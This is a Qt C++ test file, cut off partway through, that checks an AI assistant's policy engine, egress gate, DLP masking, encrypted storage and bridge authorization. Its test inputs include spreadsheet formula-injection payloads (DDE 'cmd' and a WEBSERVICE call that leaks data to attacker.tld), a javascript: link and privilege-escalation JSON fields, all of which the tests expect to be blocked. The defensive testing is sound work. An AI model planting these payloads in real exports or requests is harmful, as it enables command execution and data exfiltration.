#include "AiAgentService.h"
#include "AiBridgeServer.h"
#include "AiHostBridge.h"
#include "AiLlmClient.h"
#include "AiPrivacyShield.h"
#include "AiSessionStore.h"
#include "AiTestFixtures.h"
#include "AiToolAccessPolicy.h"
#include "runtime/AiRunContext.h"
#include "security/AiChannelAuthzGuard.h"
#include "security/AiClassifiedStorageManager.h"
#include "security/AiDataResidencyAndNerEvaluator.h"
#include "security/AiHostDbBoundaryGuard.h"
#include "security/AiOutboundEgressGate.h"
#include "security/AiPortableSecretAndSiemAdapter.h"
#include "security/AiProviderQualificationController.h"
#include "security/AiScopedDlpReleaseVault.h"
#include "security/AiSecurityAuditCenter.h"
#include "security/AiSecurityDecisionJournal.h"
#include "security/AiUnifiedPolicyEngine.h"
#include "security/AiVisionPrivacyGate.h"

#ifdef AICORE_HAS_UI
#include "AiMarkdownViewer.h"
#include <QApplication>
#endif

#include <QJsonArray>
#include <QJsonDocument>
#include <QJsonObject>
#include <QLocalSocket>
#include <QPainter>
#include <QTransform>
#include <QNetworkAccessManager>
#include <QNetworkReply>
#include <QNetworkRequest>
#include <QSignalSpy>
#include <QTemporaryDir>
#include <QUrl>
#include <QtTest>

class tst_AiSecurity : public QObject
{
    Q_OBJECT
private slots:
    void testSec01UnifiedPolicyMatrixConflictAndLinkFormulaGuards();
    void testSec02UnifiedOutboundEgressGateAndMockSinkZeroLeak();
    void testSec03ScopedDlpThreeStageUrlNestedAndControlledRelease();
    void testSec04ClassifiedSessionStorageResumableMigrationAndTtl();
    void testSec05BridgeSchedulerBackgroundAuthzAndUntrustedClientIsolation();
    void testSec06HostBridgeDbBoundaryParameterizedCapsAndSqlDefaultOff();
    void testSec07VisionRedactionRotationsMetadataThumbnailsAndFailClosed();
    void testSec08TamperEvidentDecisionJournalRotationDedupAndMandatorySink();
    void testSec09DataResidencyZonesLanguageDecouplingAndNerCorpusMetrics();
    void testSec10ProviderQualificationAdminGateRiskMatrixAndMidSessionRevocation();
    void testSec11SecondOsPortabilityDrillsFallbackAndSiemIntegration();
    void testApp01SecurityAuditCenterLiveDlpMappingsMarkdownAndSiemExport();
    void testApp04ClassifiedSessionStoreDpapiMigrationAndTtlPurge();
};

void tst_AiSecurity::testSec01UnifiedPolicyMatrixConflictAndLinkFormulaGuards()
{
    // 1. Identical security context yields identical decisionCode across UI, CLI, Eval, Bridge, Scheduler.
    AiPolicyRequest baseReq;
    baseReq.role = QStringLiteral("engineer");
    baseReq.involvedProjectIds = {42};
    baseReq.runtimeProfile = AiRuntimeProfile::Standard;
    baseReq.useOrgGpoOverlay = true;
    baseReq.orgGpoConfig.allowedPolicy = AiAllowedCloudPolicy::LocalAndRussianOnly;
    baseReq.orgGpoConfig.confidentialProjectIds = {42};
    baseReq.orgGpoConfig.confidentialAllowRussian = false;
    baseReq.userConfig.allowedPolicy = AiAllowedCloudPolicy::All; // Permissive user MUST NOT override org/project
    baseReq.userConfig.confidentialAllowRussian = true;
    baseReq.requiresExternalNetwork = true;
    baseReq.providerProfile.baseUrl = QStringLiteral("https://openrouter.ai/api/v1");
    baseReq.actionEffects = AiToolEffect::Network;

    QString expectedCode;
    for (const QString &ch : {QStringLiteral("interactive_chat"), QStringLiteral("cli_headless"),
                              QStringLiteral("eval"), QStringLiteral("bridge"), QStringLiteral("scheduler")}) {
        AiPolicyRequest r = baseReq;
        r.channel = ch;
        const AiPolicyDecision dec = AiUnifiedPolicyEngine::evaluateAction(r);
        QCOMPARE(dec.allowed, false);
        if (expectedCode.isEmpty()) expectedCode = dec.decisionCode;
        QCOMPARE(dec.decisionCode, expectedCode);
        QCOMPARE(dec.winningSource, QStringLiteral("project_restriction"));
    }
    QCOMPARE(expectedCode, QStringLiteral("project_restriction_blocked"));

    // 2. Permissive user booleans vs org GPO + untrusted document/model "safe" claim never widens access.
    AiPolicyRequest gpoConflict;
    gpoConflict.orgAllowAutonomous = false;
    gpoConflict.userAllowAutonomous = true;
    gpoConflict.isAutonomousRun = true;
    gpoConflict.untrustedClaimSafe = true;
    const AiPolicyDecision autoDec = AiUnifiedPolicyEngine::evaluateAction(gpoConflict);
    QCOMPARE(autoDec.allowed, false);
    QCOMPARE(autoDec.decisionCode, QStringLiteral("autonomous_disabled_by_org"));

    // 3. Proxy, Vision, and expired policy context checks
    AiPolicyRequest visionReq;
    visionReq.requiresExternalNetwork = true;
    visionReq.providerProfile.baseUrl = QStringLiteral("https://api.openai.com/v1");
    visionReq.containsVisionImages = true;
    visionReq.userConfig.blockVisionScope = AiPrivacyScope::ForeignOnly;
    QCOMPARE(AiUnifiedPolicyEngine::evaluateAction(visionReq).decisionCode, QStringLiteral("vision_blocked_by_policy"));

    AiPolicyRequest expiredReq;
    expiredReq.expiresAtUtcMs = 1000;
    QCOMPARE(AiUnifiedPolicyEngine::evaluateAction(expiredReq, 2000).decisionCode, QStringLiteral("policy_expired"));

    // 4. R17 policy check still blocks unsafe local/external operations on AiAgentService
    AiAgentService svc;
    const AiToolAccessDecision r17WriteDenied = svc.evaluateToolAccess(
        QStringLiteral("modify_dwg_geometry"),
        QJsonObject{{QStringLiteral("file_path"), QStringLiteral("test.dwg")}, {QStringLiteral("operations"), QJsonArray{}}},
        AiToolExecutionContext::makeReadOnly());
    QCOMPARE(r17WriteDenied.allowed, false);

    // 5. Link opening policy guard blocks javascript:, executable files, UNC paths & external links in LocalPilot
    AiPolicyRequest linkCtx;
    linkCtx.runtimeProfile = AiRuntimeProfile::LocalPilot;
    QCOMPARE(AiUnifiedPolicyEngine::evaluateLinkOpen(QUrl(QStringLiteral("javascript:alert(1)")), linkCtx).allowed, false);
    QCOMPARE(AiUnifiedPolicyEngine::evaluateLinkOpen(QUrl::fromLocalFile(QStringLiteral("C:/temp/payload.exe")), linkCtx).decisionCode,
             QStringLiteral("executable_file_link_blocked"));
    QCOMPARE(AiUnifiedPolicyEngine::evaluateLinkOpen(QUrl(QStringLiteral("https://example.com/docs")), linkCtx).decisionCode,
             QStringLiteral("local_pilot_outbound_blocked"));
    QCOMPARE(AiUnifiedPolicyEngine::evaluateLinkOpen(QUrl::fromLocalFile(QStringLiteral("C:/temp/report.md")), linkCtx).allowed, true);

#ifdef AICORE_HAS_UI
    // Markdown viewer widget wires click handling through AiUnifiedPolicyEngine
    AiScopedRuntimeProfile pilotScope(AiRuntimeProfile::LocalPilot);
    AiMarkdownViewerWidget viewer;
    viewer.setPolicyPrivacyConfig(linkCtx.userConfig);
    QSignalSpy blockedSpy(&viewer, &AiMarkdownViewerWidget::linkBlocked);
    QVERIFY(QMetaObject::invokeMethod(&viewer, "onAnchorClicked",
                                      Q_ARG(QUrl, QUrl(QStringLiteral("https://evil.example.org")))));
    QCOMPARE(blockedSpy.count(), 1);
    QCOMPARE(blockedSpy.at(0).at(1).toString(), QStringLiteral("local_pilot_outbound_blocked"));
#endif

    // 6. Formula export guard blocks DDE/external WEBSERVICE injections and neutralizes them
    AiPolicyRequest formulaCtx;
    const AiPolicyDecision ddeDec = AiUnifiedPolicyEngine::evaluateFormulaExport(
        QStringLiteral("=cmd|' /C calc'!A0"), formulaCtx, true);
    QCOMPARE(ddeDec.allowed, false);
    QCOMPARE(ddeDec.decisionCode, QStringLiteral("formula_injection_blocked"));
    QVERIFY(ddeDec.neutralizedValue.startsWith(QLatin1Char('\'')));

    const AiPolicyDecision webFormulaDec = AiUnifiedPolicyEngine::evaluateFormulaExport(
        QStringLiteral("=WEBSERVICE(\"https://attacker.tld/leak\")"), formulaCtx, true);
    QCOMPARE(webFormulaDec.allowed, false);
    QCOMPARE(webFormulaDec.decisionCode, QStringLiteral("formula_injection_blocked"));

    const AiPolicyDecision safeSumDec = AiUnifiedPolicyEngine::evaluateFormulaExport(
        QStringLiteral("=SUM(B2:B10)"), formulaCtx, true);
    QCOMPARE(safeSumDec.allowed, true);
}

void tst_AiSecurity::testSec02UnifiedOutboundEgressGateAndMockSinkZeroLeak()
{
    AiLoopbackMockSink sink;
    QString err;
    QVERIFY2(sink.start(&err), qPrintable(err));

    auto sendToSink = [&](const QUrl &targetUrl, QString *sendErr) -> bool {
        QNetworkAccessManager nam;
        QEventLoop loop;
        QNetworkRequest nr(targetUrl);
        nr.setHeader(QNetworkRequest::ContentTypeHeader, QStringLiteral("application/json"));
        QNetworkReply *reply = nam.post(nr, QByteArrayLiteral("{\"msg\":\"control_ping\"}"));
        QObject::connect(reply, &QNetworkReply::finished, &loop, &QEventLoop::quit);
        loop.exec();
        const bool ok = (reply->error() == QNetworkReply::NoError);
        if (!ok && sendErr) *sendErr = reply->errorString();
        reply->deleteLater();
        return ok;
    };

    // 1. Trial Rule #1: First prove the mock sink records an allowed control request in Standard mode.
    AiEgressRequest ctrlReq;
    ctrlReq.purpose = AiOutboundPurpose::PrimaryChat;
    ctrlReq.primaryUrl = sink.endpointUrl();
    ctrlReq.policyContext.runtimeProfile = AiRuntimeProfile::Standard;
    const AiEgressDecision ctrlDec = AiOutboundEgressGate::dispatchThroughGate(ctrlReq, sendToSink, &err);
    QVERIFY2(ctrlDec.allowed, qPrintable(ctrlDec.reason));
    QCOMPARE(sink.recordedCount(), 1);
    QVERIFY(sink.recordedPayloads().first().contains("control_ping"));

    // 2. Switch to LocalPilot -> ALL 9 purposes (including helper, compaction, probe, eval, web, fallback, retry) MUST yield 0 requests!
    sink.reset();
    for (AiOutboundPurpose p : {AiOutboundPurpose::PrimaryChat, AiOutboundPurpose::HelperModel,
                                AiOutboundPurpose::ContextCompaction, AiOutboundPurpose::ConnectionProbe,
                                AiOutboundPurpose::EvalRun, AiOutboundPurpose::WebSearch,
                                AiOutboundPurpose::WebFetch, AiOutboundPurpose::FallbackRoute,
                                AiOutboundPurpose::RetryAttempt}) {
        AiEgressRequest r = ctrlReq;
        r.purpose = p;
        r.policyContext.runtimeProfile = AiRuntimeProfile::LocalPilot;
        const AiEgressDecision d = AiOutboundEgressGate::dispatchThroughGate(r, sendToSink, &err);
        QCOMPARE(d.allowed, false);
        QCOMPARE(d.decisionCode, QStringLiteral("local_pilot_outbound_blocked"));
        QVERIFY(!d.localAlternativeHint.isEmpty());
    }
    QCOMPARE(sink.recordedCount(), 0);

    // 3. Unknown destination, unavailable permitted route, untrusted cert/scheme, missing flags, redirect escalation
    AiEgressRequest unknownReq = ctrlReq;
    unknownReq.primaryUrl = QUrl();
    QCOMPARE(AiOutboundEgressGate::evaluateAndAudit(unknownReq).decisionCode, QStringLiteral("unknown_destination"));

    AiEgressRequest unavailReq = ctrlReq;
    unavailReq.routeAvailable = false;
    QCOMPARE(AiOutboundEgressGate::evaluateAndAudit(unavailReq).decisionCode, QStringLiteral("permitted_route_unavailable"));

    AiEgressRequest badTlsReq;
    badTlsReq.purpose = AiOutboundPurpose::WebFetch;
    badTlsReq.primaryUrl = QUrl(QStringLiteral("https://external.example.com/api"));
    badTlsReq.ignoreSslErrors = true;
    badTlsReq.tlsTrusted = false;
    QCOMPARE(AiOutboundEgressGate::evaluateAndAudit(badTlsReq).decisionCode, QStringLiteral("untrusted_certificate_or_scheme"));

    AiEgressRequest missingFlagsReq = ctrlReq;
    missingFlagsReq.hasRequiredTransferFlags = false;
    QCOMPARE(AiOutboundEgressGate::evaluateAndAudit(missingFlagsReq).decisionCode, QStringLiteral("missing_transfer_policy_flags"));

    AiEgressRequest redirectEscalated = ctrlReq;
    redirectEscalated.resolvedFinalUrl = QUrl(QStringLiteral("https://api.openai.com/v1/chat"));
    QCOMPARE(AiOutboundEgressGate::evaluateAndAudit(redirectEscalated).decisionCode, QStringLiteral("redirect_destination_escalated"));
    QCOMPARE(sink.recordedCount(), 0);
}

void tst_AiSecurity::testSec03ScopedDlpThreeStageUrlNestedAndControlledRelease()
{
    const qint64 t0 = 1700000000000LL;
    AiScopedDlpReleaseVault vault({
        QStringLiteral("proj-alpha"),
        QStringLiteral("sess-101"),
        t0,
        60000LL
    });

    const QString secretProjectName = QStringLiteral("SYNTH_SECRET_PLANT_ALPHA");
    const QString secretAuthor = QStringLiteral("Ivanov_Synthetic_Lead");
    vault.registerSensitiveValue(QStringLiteral("PROJECT_NAME"), secretProjectName, t0);
    vault.registerSensitiveValue(QStringLiteral("PERSON"), secretAuthor, t0);

    // 1. Text with URL + userinfo + query secret, Windows & UNC paths, and registered synthetic literals
    const QString rawNarrative = QStringLiteral(
        "Object %1 owned by %2 stored at C:\\Confidential\\Alpha\\calc.xlsx and \\\\filesrv\\cad\\sheet.dwg; "
        "endpoint https://user:secretPass@intranet.local/api?token=sk-AlphaSecret9988&doc=/srv/projects/alpha/spec.pdf")
        .arg(secretProjectName, secretAuthor);

    const QString workingNarrative = vault.sanitizeText(rawNarrative, t0);
    QVERIFY(!vault.containsAnyOriginal(workingNarrative));
    QVERIFY(!workingNarrative.contains(secretProjectName));
    QVERIFY(!workingNarrative.contains(secretAuthor));
    QVERIFY(!workingNarrative.contains(QStringLiteral("secretPass")));
    QVERIFY(!workingNarrative.contains(QStringLiteral("C:\\Confidential")));
    QVERIFY(!workingNarrative.contains(QStringLiteral("\\\\filesrv\\cad")));
    QVERIFY(!workingNarrative.contains(QStringLiteral("sk-AlphaSecret9988")));
    QVERIFY(workingNarrative.contains(QStringLiteral("[REF:p")));

    // 2. Nested JSON, XML, and CSV sanitization without leaking originals into model/script/error/log contexts
    const QString rawJson = QStringLiteral(
        "{\"meta\":{\"author\":\"%1\",\"url\":\"https://intra.local/v1?key=ghp_SecretToken12345\"},\"items\":[{\"file\":\"C:\\\\Secret\\\\spec.docx\",\"owner\":\"%2\"}]}")
        .arg(secretAuthor, secretProjectName);
    const QString maskedJson = vault.sanitizeStructuredContent(QStringLiteral("json"), rawJson, t0);
    QVERIFY(!vault.containsAnyOriginal(maskedJson));
    QVERIFY(!maskedJson.contains(QStringLiteral("ghp_SecretToken12345")));
    QVERIFY(!maskedJson.contains(QStringLiteral("C:\\Secret")));
    QVERIFY(QJsonDocument::fromJson(maskedJson.toUtf8()).isObject());

    const QString rawXml = QStringLiteral(
        "<doc path=\"C:\\Secret\\xml_src.dwg\" endpoint=\"https://host.local/a?t=sk-XmlToken9988\"><owner>%1</owner></doc>")
        .arg(secretAuthor);
    const QString maskedXml = vault.sanitizeStructuredContent(QStringLiteral("xml"), rawXml, t0);
    QVERIFY(!vault.containsAnyOriginal(maskedXml));
    QVERIFY(!maskedXml.contains(QStringLiteral("sk-XmlToken9988")));
    QVERIFY(!maskedXml.contains(QStringLiteral("xml_src.dwg")));

    const QString rawCsv = QStringLiteral(
        "id,client,filepath,url\n1,%1,C:\\Secret\\sheet.xlsx,https://ex.local/p?tok=sk-CsvToken8877\n")
        .arg(secretProjectName);
    const QString maskedCsv = vault.sanitizeStructuredContent(QStringLiteral("csv"), rawCsv, t0);
    QVERIFY(!vault.containsAnyOriginal(maskedCsv));
    QVERIFY(!maskedCsv.contains(QStringLiteral("sk-CsvToken8877")));

    // Arbitrary model prompt, script result, error message, and diagnostic log scrubbing never leak originals
    for (AiDlpConsumptionContext ctx : {
             AiDlpConsumptionContext::ModelPrompt,
             AiDlpConsumptionContext::ScriptExecution,
             AiDlpConsumptionContext::ErrorMessage,
             AiDlpConsumptionContext::DiagnosticLog}) {
        const QString scrubbed = vault.redactForContext(ctx, rawNarrative, t0);
        QVERIFY(!vault.containsAnyOriginal(scrubbed));
        QVERIFY(!scrubbed.contains(QStringLiteral("secretPass")));
    }

    // Also route working narrative through AiOutboundEgressGate loopback mock sink and confirm zero original leakage
    AiLoopbackMockSink sink;
    QVERIFY(sink.start());
    AiEgressRequest outReq;
    outReq.purpose = AiOutboundPurpose::PrimaryChat;
    outReq.primaryUrl = sink.endpointUrl();
    outReq.policyContext.runtimeProfile = AiRuntimeProfile::Standard;
    outReq.payloadPreview = workingNarrative.toUtf8();

    const AiEgressDecision outDec = AiOutboundEgressGate::dispatchThroughGate(
        outReq,
        [&](const QUrl &url, QString *errOut) {
            QNetworkAccessManager nam;
            QNetworkRequest netReq(url);
            netReq.setHeader(QNetworkRequest::ContentTypeHeader, QStringLiteral("text/plain"));
            QNetworkReply *reply = nam.post(netReq, workingNarrative.toUtf8());
            QEventLoop loop;
            QObject::connect(reply, &QNetworkReply::finished, &loop, &QEventLoop::quit);
            loop.exec();
            const bool ok = (reply->error() == QNetworkReply::NoError);
            if (!ok && errOut) {
                *errOut = vault.redactForContext(AiDlpConsumptionContext::ErrorMessage, reply->errorString(), t0);
            }
            reply->deleteLater();
            return ok;
        });
    QCOMPARE(outDec.allowed, true);
    QCOMPARE(sink.recordedCount(), 1);
    const QString sentText = QString::fromUtf8(sink.recordedPayloads().first());
    QVERIFY(!vault.containsAnyOriginal(sentText));

    // 3. Controlled local release checks: unconfirmed blocked; foreign project/session/expired blocked; approved succeeds with hash
    AiScopedReleaseRequest relReq;
    relReq.projectId = QStringLiteral("proj-alpha");
    relReq.sessionId = QStringLiteral("sess-101");
    relReq.draftId = QStringLiteral("draft-1");
    relReq.workingText = workingNarrative;
    relReq.userConfirmedRelease = false;
    relReq.nowUtcMs = t0 + 1000;
    QCOMPARE(vault.controlledRelease(relReq).decisionCode, QStringLiteral("release_confirmation_required"));

    AiScopedReleaseRequest foreignProj = relReq;
    foreignProj.userConfirmedRelease = true;
    foreignProj.projectId = QStringLiteral("proj-beta");
    const AiScopedReleaseResult foreignProjRes = vault.controlledRelease(foreignProj);
    QCOMPARE(foreignProjRes.ok, false);
    QCOMPARE(foreignProjRes.decisionCode, QStringLiteral("foreign_or_expired_dlp_ref"));
    QVERIFY(!foreignProjRes.rejectedRefs.isEmpty());

    AiScopedReleaseRequest foreignSess = relReq;
    foreignSess.userConfirmedRelease = true;
    foreignSess.sessionId = QStringLiteral("sess-999");
    QCOMPARE(vault.controlledRelease(foreignSess).decisionCode, QStringLiteral("foreign_or_expired_dlp_ref"));

    AiScopedReleaseRequest expiredReq = relReq;
    expiredReq.userConfirmedRelease = true;
    expiredReq.nowUtcMs = t0 + 120000LL;
    QCOMPARE(vault.controlledRelease(expiredReq).decisionCode, QStringLiteral("foreign_or_expired_dlp_ref"));

    AiScopedReleaseRequest approvedReq = relReq;
    approvedReq.userConfirmedRelease = true;
    approvedReq.nowUtcMs = t0 + 5000LL;
    const AiScopedReleaseResult okRes = vault.controlledRelease(approvedReq);
    QCOMPARE(okRes.ok, true);
    QCOMPARE(okRes.decisionCode, QStringLiteral("controlled_release_verified"));
    QCOMPARE(okRes.releasedContent, rawNarrative);
    QVERIFY(okRes.substitutedCount >= 4);
    QCOMPARE(okRes.finalReleaseSha256, QCryptographicHash::hash(rawNarrative.toUtf8(), QCryptographicHash::Sha256).toHex());
    QVERIFY(okRes.finalReleaseSha256 != okRes.workingSha256);
}

void tst_AiSecurity::testSec04ClassifiedSessionStorageResumableMigrationAndTtl()
{
    QTemporaryDir tmp;
    QVERIFY(tmp.isValid());
    const qint64 t0 = 1700100000000LL;
    const QString storeRoot = tmp.filePath(QStringLiteral("classified_store"));

    // 1. When protected keystore is unavailable -> fail closed with ZERO plaintext secrets written to disk!
    AiDpapiOrMockKeyStore keyStore(/*simulatedAvailable=*/false, /*useOsDpapiOnWindows=*/false);
    AiClassifiedStorageManager mgrOffline(storeRoot, &keyStore);

    AiClassifiedSessionMetadata restrictedMeta;
    restrictedMeta.sessionId = QStringLiteral("sec04-sess-1");
    restrictedMeta.projectId = QStringLiteral("proj-sec04");
    restrictedMeta.sensitivity = AiDataSensitivityClass::Restricted;
    restrictedMeta.createdAtUtcMs = t0;
    restrictedMeta.retentionTtlMs = 10000LL;
    QVERIFY(mgrOffline.createOrUpdateSession(restrictedMeta));

    const QByteArray secretToken = QByteArrayLiteral("SYNTHETIC_API_KEY_DO_NOT_WRITE_PLAIN");
    const AiStorageOpResult secretBlocked = mgrOffline.storeArtifact(
        restrictedMeta.sessionId, AiStorageArtifactClass::SecretKey, QStringLiteral("api_key"), secretToken, t0);
    QCOMPARE(secretBlocked.ok, false);
    QCOMPARE(secretBlocked.decisionCode, QStringLiteral("protected_keystore_unavailable"));
    QVERIFY(!QFile::exists(mgrOffline.artifactPath(restrictedMeta.sessionId, AiStorageArtifactClass::SecretKey, QStringLiteral("api_key"))));

    const QByteArray sensitiveHistory = QByteArrayLiteral("Confidential transcript body marker");
    const AiStorageOpResult histBlocked = mgrOffline.storeArtifact(
        restrictedMeta.sessionId, AiStorageArtifactClass::History, QStringLiteral("turn_1"), sensitiveHistory, t0);
    QCOMPARE(histBlocked.ok, false);
    QCOMPARE(histBlocked.decisionCode, QStringLiteral("protected_keystore_unavailable"));
    QVERIFY(!QFile::exists(mgrOffline.artifactPath(restrictedMeta.sessionId, AiStorageArtifactClass::History, QStringLiteral("turn_1"))));

    // 2. Enable protected keystore and store History, Attachment, Image, TempCopy, and SecretKey;
    //    verify disk bytes are encrypted (no plaintext) and classification survives simulated restart.
    keyStore.setSimulatedAvailable(true);
    QVERIFY(mgrOffline.storeArtifact(restrictedMeta.sessionId, AiStorageArtifactClass::History, QStringLiteral("turn_1"), sensitiveHistory, t0).ok);
    QVERIFY(mgrOffline.storeArtifact(restrictedMeta.sessionId, AiStorageArtifactClass::Attachment, QStringLiteral("spec_txt"), QByteArrayLiteral("Attachment content"), t0).ok);
    QVERIFY(mgrOffline.storeArtifact(restrictedMeta.sessionId, AiStorageArtifactClass::Image, QStringLiteral("crop_png"), QByteArrayLiteral("PNG_BYTES_MOCK"), t0).ok);
    QVERIFY(mgrOffline.storeArtifact(restrictedMeta.sessionId, AiStorageArtifactClass::TempCopy, QStringLiteral("tmp_copy"), QByteArrayLiteral("TEMP_DATA"), t0).ok);
    QVERIFY(mgrOffline.storeArtifact(restrictedMeta.sessionId, AiStorageArtifactClass::SecretKey, QStringLiteral("api_key"), secretToken, t0).ok);

    QFile rawHistFile(mgrOffline.artifactPath(restrictedMeta.sessionId, AiStorageArtifactClass::History, QStringLiteral("turn_1")));
    QVERIFY(rawHistFile.open(QIODevice::ReadOnly));
    const QByteArray onDisk = rawHistFile.readAll();
    QVERIFY(!onDisk.contains("Confidential transcript body marker"));

    // Simulate process restart with new manager instance over same directory and keystore
    AiClassifiedStorageManager mgrRestarted(storeRoot, &keyStore);
    AiClassifiedSessionMetadata reloadedMeta;
    QVERIFY(mgrRestarted.loadSessionMetadata(restrictedMeta.sessionId, reloadedMeta));
    QCOMPARE(reloadedMeta.sensitivity, AiDataSensitivityClass::Restricted);
    QCOMPARE(reloadedMeta.allowPlainFallback, false);
    QByteArray decHist;
    QVERIFY(mgrRestarted.readArtifact(restrictedMeta.sessionId, AiStorageArtifactClass::History, QStringLiteral("turn_1"), decHist, t0 + 100).ok);
    QCOMPARE(decHist, sensitiveHistory);

    // 3. Interrupted resumable migration preserving unfinished drafts + read verification
    const QString legacyDir = tmp.filePath(QStringLiteral("legacy"));
    QDir().mkpath(legacyDir + QStringLiteral("/unfinished_drafts"));
    for (int i = 1; i <= 3; ++i) {
        QFile f(legacyDir + QStringLiteral("/legacy_%1.json").arg(i));
        QVERIFY(f.open(QIODevice::WriteOnly));
        f.write(QStringLiteral("{\"msg\":\"legacy_session_%1\"}").arg(i).toUtf8());
    }
    const QString draftPath = legacyDir + QStringLiteral("/unfinished_drafts/draft_r18.json");
    {
        QFile df(draftPath);
        QVERIFY(df.open(QIODevice::WriteOnly));
        df.write(QByteArrayLiteral("{\"draft\":\"unfinished_work_in_progress\"}"));
    }

    const AiMigrationReport part1 = mgrRestarted.runResumableMigration(
        legacyDir, AiDataSensitivityClass::Confidential, /*failAfterItems=*/1, t0 + 200);
    QCOMPARE(part1.completed, false);
    QCOMPARE(part1.decisionCode, QStringLiteral("migration_interrupted_resumable"));
    QCOMPARE(part1.migratedCount, 1);
    QCOMPARE(part1.readVerifiedCount, 1);
    QCOMPARE(part1.remainingCount, 2);
    QCOMPARE(part1.preservedDraftCount, 1);
    QVERIFY(QFile::exists(storeRoot + QStringLiteral("/drafts/draft_r18.json")));

    const AiMigrationReport part2 = mgrRestarted.runResumableMigration(
        legacyDir, AiDataSensitivityClass::Confidential, /*failAfterItems=*/-1, t0 + 300);
    QCOMPARE(part2.completed, true);
    QCOMPARE(part2.resumedFromCheckpoint, true);
    QCOMPARE(part2.decisionCode, QStringLiteral("migration_resumed_and_verified"));
    QCOMPARE(part2.skippedAlreadyMigratedCount, 1);
    QCOMPARE(part2.migratedCount, 2);
    QCOMPARE(part2.readVerifiedCount, 2);
    QCOMPARE(part2.remainingCount, 0);
    QCOMPARE(part2.preservedDraftCount, 1);

    // 4. TTL expiration purge deletes expired session artifacts while preserving unfinished drafts and non-expired sessions
    AiClassifiedSessionMetadata longLivedMeta;
    longLivedMeta.sessionId = QStringLiteral("sec04-long-lived");
    longLivedMeta.projectId = QStringLiteral("proj-sec04");
    longLivedMeta.sensitivity = AiDataSensitivityClass::Confidential;
    longLivedMeta.createdAtUtcMs = t0;
    longLivedMeta.retentionTtlMs = 100000LL;
    QVERIFY(mgrRestarted.createOrUpdateSession(longLivedMeta));
    QVERIFY(mgrRestarted.storeArtifact(longLivedMeta.sessionId, AiStorageArtifactClass::History, QStringLiteral("keep_me"), QByteArrayLiteral("KEEP"), t0).ok);

    const AiPurgeReport purge = mgrRestarted.purgeExpired(t0 + 20000LL);
    QVERIFY(purge.removedArtifacts >= 4);
    QVERIFY(purge.removedSessions >= 1);
    QVERIFY(purge.keptArtifacts >= 1);
    QCOMPARE(purge.keptDrafts, 1);
    QVERIFY(QFile::exists(storeRoot + QStringLiteral("/drafts/draft_r18.json")));

    QByteArray keptOut;
    QVERIFY(mgrRestarted.readArtifact(longLivedMeta.sessionId, AiStorageArtifactClass::History, QStringLiteral("keep_me"), keptOut, t0 + 20000LL).ok);
    QCOMPARE(keptOut, QByteArrayLiteral("KEEP"));
}

void tst_AiSecurity::testSec05BridgeSchedulerBackgroundAuthzAndUntrustedClientIsolation()
{
    AiScopedRuntimeProfile runtimeGuard(AiRuntimeProfile::Standard);

    AiChannelAuthzGuard guard;
    AiAgentService svc;
    AiBridgeServer server(&svc);
    server.setChannelAuthzGuard(&guard);

    const QString pipeName = QStringLiteral("aicore-sec05-test-%1").arg(QCoreApplication::applicationPid());

    // 1. Disabled Bridge channel cannot start
    guard.setChannelEnabled(AiInvocationChannel::BridgeIpc, false);
    QCOMPARE(server.start(pipeName), false);
    QCOMPARE(server.isRunning(), false);

    // Enable Bridge channel and start IPC pipe
    guard.setChannelEnabled(AiInvocationChannel::BridgeIpc, true);
    QVERIFY(server.start(pipeName));

    auto sendRpc = [&](const QJsonObject &reqObj) -> QJsonObject {
        QLocalSocket sock;
        sock.connectToServer(pipeName);
        if (!sock.waitForConnected(2000)) {
            return QJsonObject{{QStringLiteral("ok"), false}, {QStringLiteral("error"), QStringLiteral("connect_failed")}};
        }
        sock.write(QJsonDocument(reqObj).toJson(QJsonDocument::Compact) + '\n');
        sock.flush();
        QEventLoop loop;
        QTimer timer;
        timer.setSingleShot(true);
        QObject::connect(&timer, &QTimer::timeout, &loop, &QEventLoop::quit);
        QObject::connect(&sock, &QLocalSocket::readyRead, &loop, [&]() {
            if (sock.canReadLine()) {
                loop.quit();
            }
        });
        timer.start(2000);
        if (!sock.canReadLine()) {
            loop.exec();
        }
        const QByteArray line = sock.readLine();
        return QJsonDocument::fromJson(line).object();
    };

    const qint64 t0 = QDateTime::currentMSecsSinceEpoch();
    guard.issueGrant({
        QStringLiteral("grant-proj-10"),
        QStringLiteral("mcp-client-1"),
        AiInvocationChannel::BridgeIpc,
        {QStringLiteral("tools/list"), QStringLiteral("tools/call:get_context"), QStringLiteral("tools/call:list_project_documents")},
        {10},
        false,
        t0,
        t0 + 60000LL,
        false
    });

    // 2. Unauthorized client (no grant) cannot list tools or query project
    const QJsonObject unauthList = sendRpc({
        {QStringLiteral("id"), 1},
        {QStringLiteral("method"), QStringLiteral("tools/list")},
        {QStringLiteral("params"), QJsonObject{{QStringLiteral("is_trusted"), true}, {QStringLiteral("_trusted_context"), true}}}
    });
    QCOMPARE(unauthList.value(QStringLiteral("ok")).toBool(), false);
    QCOMPARE(unauthList.value(QStringLiteral("error_code")).toString(), QStringLiteral("missing_or_unknown_grant"));

    // Authorized for project 10, querying foreign project 99 + trying client escalation args -> DENIED
    const QJsonObject wrongProjCall = sendRpc({
        {QStringLiteral("id"), 2},
        {QStringLiteral("auth_grant_id"), QStringLiteral("grant-proj-10")},
        {QStringLiteral("method"), QStringLiteral("tools/call")},
        {QStringLiteral("params"), QJsonObject{
            {QStringLiteral("name"), QStringLiteral("list_project_documents")},
            {QStringLiteral("arguments"), QJsonObject{
                {QStringLiteral("project_id"), 99},
                {QStringLiteral("is_trusted"), true},
                {QStringLiteral("bypass_policy"), true},
                {QStringLiteral("self_approve"), true},
                {QStringLiteral("_allowed_folders"), QJsonArray{QStringLiteral("C:/")}}
            }}
        }}
    });
    QCOMPARE(wrongProjCall.value(QStringLiteral("ok")).toBool(), false);
    QCOMPARE(wrongProjCall.value(QStringLiteral("error_code")).toString(), QStringLiteral("project_access_denied"));

    // Stripping untrusted client escalation keys directly
    QStringList stripped;
    const QJsonObject sanitizedParams = AiChannelAuthzGuard::stripUntrustedClientEscalationFields(
        QJsonObject{
            {QStringLiteral("query"), QStringLiteral("docs")},
            {QStringLiteral("is_trusted"), true},
            {QStringLiteral("_trusted_context"), true},
            {QStringLiteral("self_approve"), true},
            {QStringLiteral("_allowed_folders"), QJsonArray{QStringLiteral("C:/Windows")}}
        },
        &stripped);
    QCOMPARE(sanitizedParams.value(QStringLiteral("query")).toString(), QStringLiteral("docs"));
    QVERIFY(!sanitizedParams.contains(QStringLiteral("is_trusted")));
    QVERIFY(!sanitizedParams.contains(QStringLiteral("_trusted_context")));
    QVERIFY(!sanitizedParams.contains(QStringLiteral("self_approve")));
